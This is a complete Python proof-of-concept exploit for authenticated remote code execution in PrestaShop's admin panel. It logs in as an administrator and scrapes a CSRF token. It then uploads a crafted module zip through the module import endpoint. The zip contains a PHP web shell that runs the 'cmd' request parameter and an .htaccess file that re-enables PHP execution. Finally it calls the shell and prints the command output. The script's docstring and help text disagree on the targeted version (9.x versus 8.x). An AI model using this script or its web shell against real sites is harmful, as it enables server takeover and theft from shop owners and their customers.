#!/usr/bin/env python3
"""
PrestaShop 9.x Admin RCE PoC
Module import endpoint - no file extension validation on zip contents
Auth required: admin with module management permission
"""
import argparse
import io
import re
import sys
import zipfile

import requests

SHELL_PAYLOAD = '<?php if(isset($_REQUEST["cmd"])){echo "<pre>".shell_exec($_REQUEST["cmd"])."</pre>";}?>'


def admin_sf_url(base, admin_dir, path):
    return f"{base}/{admin_dir}/index.php/{path}"


def login(session, base, admin_dir, username, password, timeout):
    login_url = f"{base}/{admin_dir}/index.php/login"
    r = session.get(login_url, timeout=timeout, verify=False, allow_redirects=True)
    # Extract hidden _token from Symfony login form
    m = re.search(r'name="_token"\s+value="([^"]+)"', r.text)
    if not m:
        m = re.search(r'id="_token"[^>]+value="([^"]+)"', r.text)
    token = m.group(1) if m else ""
    data = {
        "email": username,
        "passwd": password,
        "_token": token,
        "submit_login": "",
    }
    # Form action is /login?_token= (empty), CSRF token goes in POST body
    post_url = f"{base}/{admin_dir}/index.php/login?_token="
    r = session.post(post_url, data=data, timeout=timeout, verify=False, allow_redirects=False)
    if r.status_code == 302:
        loc = r.headers.get("Location", "")
        if "AdminDashboard" in loc or ("login" not in loc and admin_dir in loc):
            return True
    return False


def get_sf_token(session, base, admin_dir, timeout):
    url = f"{base}/{admin_dir}/index.php/improve/modules/manage"
    r = session.get(url, timeout=timeout, verify=False, allow_redirects=True)
    # Token appears in data attributes or hidden inputs on the modules page
    m = re.search(r'["\']_token["\']\s*:\s*["\']([A-Za-z0-9_\-\.]+)["\']', r.text)
    if not m:
        m = re.search(r'name="_token"[^>]+value="([^"]+)"', r.text)
    if not m:
        m = re.search(r'_token=([A-Za-z0-9_\-\.]+)', r.text)
    return m.group(1) if m else ""


def build_module_zip(mod_name, shell_name):
    module_php = f"""<?php
if (!defined('_PS_VERSION_')) exit;

class {mod_name.capitalize()} extends Module {{
    public function __construct() {{
        $this->name = '{mod_name}';
        $this->tab = 'others';
        $this->version = '1.0.0';
        $this->author = 'test';
        parent::__construct();
        $this->displayName = $this->l('{mod_name}');
        $this->description = $this->l('test');
    }}
    public function install() {{ return parent::install(); }}
    public function uninstall() {{ return parent::uninstall(); }}
}}
"""
    # .htaccess override: allow PHP execution inside our module dir despite parent modules/.htaccess deny
    htaccess = "<Files \"*.php\">\n    Require all granted\n</Files>\n"
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(f"{mod_name}/{mod_name}.php", module_php)
        zf.writestr(f"{mod_name}/{shell_name}", SHELL_PAYLOAD)
        zf.writestr(f"{mod_name}/.htaccess", htaccess)
    return buf.getvalue()


def upload_module(session, base, admin_dir, sf_token, mod_name, shell_name, zip_bytes, timeout):
    url = f"{base}/{admin_dir}/index.php/improve/modules/import?_token={sf_token}"
    r = session.post(
        url,
        files={"file_uploaded": (f"{mod_name}.zip", zip_bytes, "application/zip")},
        headers={"X-Requested-With": "XMLHttpRequest"},
        timeout=timeout,
        verify=False,
        allow_redirects=True,
    )
    return r


def trigger_shell(session, base, mod_name, shell_name, cmd, timeout):
    shell_url = f"{base}/modules/{mod_name}/{shell_name}?cmd={requests.utils.quote(cmd)}"
    r = session.get(shell_url, timeout=timeout, verify=False)
    return r


def main():
    ap = argparse.ArgumentParser(description="PrestaShop 8.x admin module-import RCE PoC")
    ap.add_argument("-t", "--target", required=True, help="Base URL, e.g. http://localhost:8082")
    ap.add_argument("-a", "--admin-dir", default="admin1", help="Admin directory name (default: admin1)")
    ap.add_argument("-u", "--username", required=True, help="Admin email")
    ap.add_argument("-p", "--password", required=True, help="Admin password")
    ap.add_argument("--cmd", default="id", help="OS command to execute (default: id)")
    ap.add_argument("--mod-name", default="vulnrmod", help="Module name to use (default: vulnrmod)")
    ap.add_argument("--shell-name", default="shell.php", help="Shell filename inside zip (default: shell.php)")
    ap.add_argument("--timeout", type=int, default=30)
    args = ap.parse_args()

    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0"})

    base = args.target.rstrip("/")

    print(f"[*] Logging in to {base}/{args.admin_dir}/...")
    if not login(session, base, args.admin_dir, args.username, args.password, args.timeout):
        print("[-] Login failed. Check credentials and admin directory.")
        sys.exit(1)
    print("[+] Logged in successfully")

    print("[*] Fetching Symfony CSRF token...")
    sf_token = get_sf_token(session, base, args.admin_dir, args.timeout)
    if not sf_token:
        print("[-] Could not retrieve _token. Dumping page for debugging:")
        url = f"{base}/{args.admin_dir}/index.php/improve/modules/manage"
        r = session.get(url, timeout=args.timeout, verify=False)
        print(r.text[:2000])
        sys.exit(1)
    print(f"[+] Got _token: {sf_token}")

    print(f"[*] Building module zip with shell '{args.shell_name}'...")
    zip_bytes = build_module_zip(args.mod_name, args.shell_name)
    print(f"[+] Zip built ({len(zip_bytes)} bytes)")

    print(f"[*] Uploading module '{args.mod_name}'...")
    r = upload_module(session, base, args.admin_dir, sf_token, args.mod_name, args.shell_name, zip_bytes, args.timeout)
    print(f"[+] Upload response: HTTP {r.status_code}")
    if r.status_code not in (200, 201) or "error" in r.text.lower():
        print(f"[!] Upload may have failed. Response body (first 500 chars):\n{r.text[:500]}")
    else:
        print(f"[+] Upload response body (first 300 chars):\n{r.text[:300]}")

    shell_url = f"{base}/modules/{args.mod_name}/{args.shell_name}"
    print(f"[*] Triggering shell at {shell_url}?cmd={args.cmd}")
    r2 = trigger_shell(session, base, args.mod_name, args.shell_name, args.cmd, args.timeout)
    print(f"[+] Shell response: HTTP {r2.status_code}")
    if r2.status_code == 200 and r2.text.strip():
        print(f"\n[+] COMMAND OUTPUT:\n{r2.text.strip()}")
    else:
        print(f"[!] Unexpected shell response:\n{r2.text[:300]}")


if __name__ == "__main__":
    main()
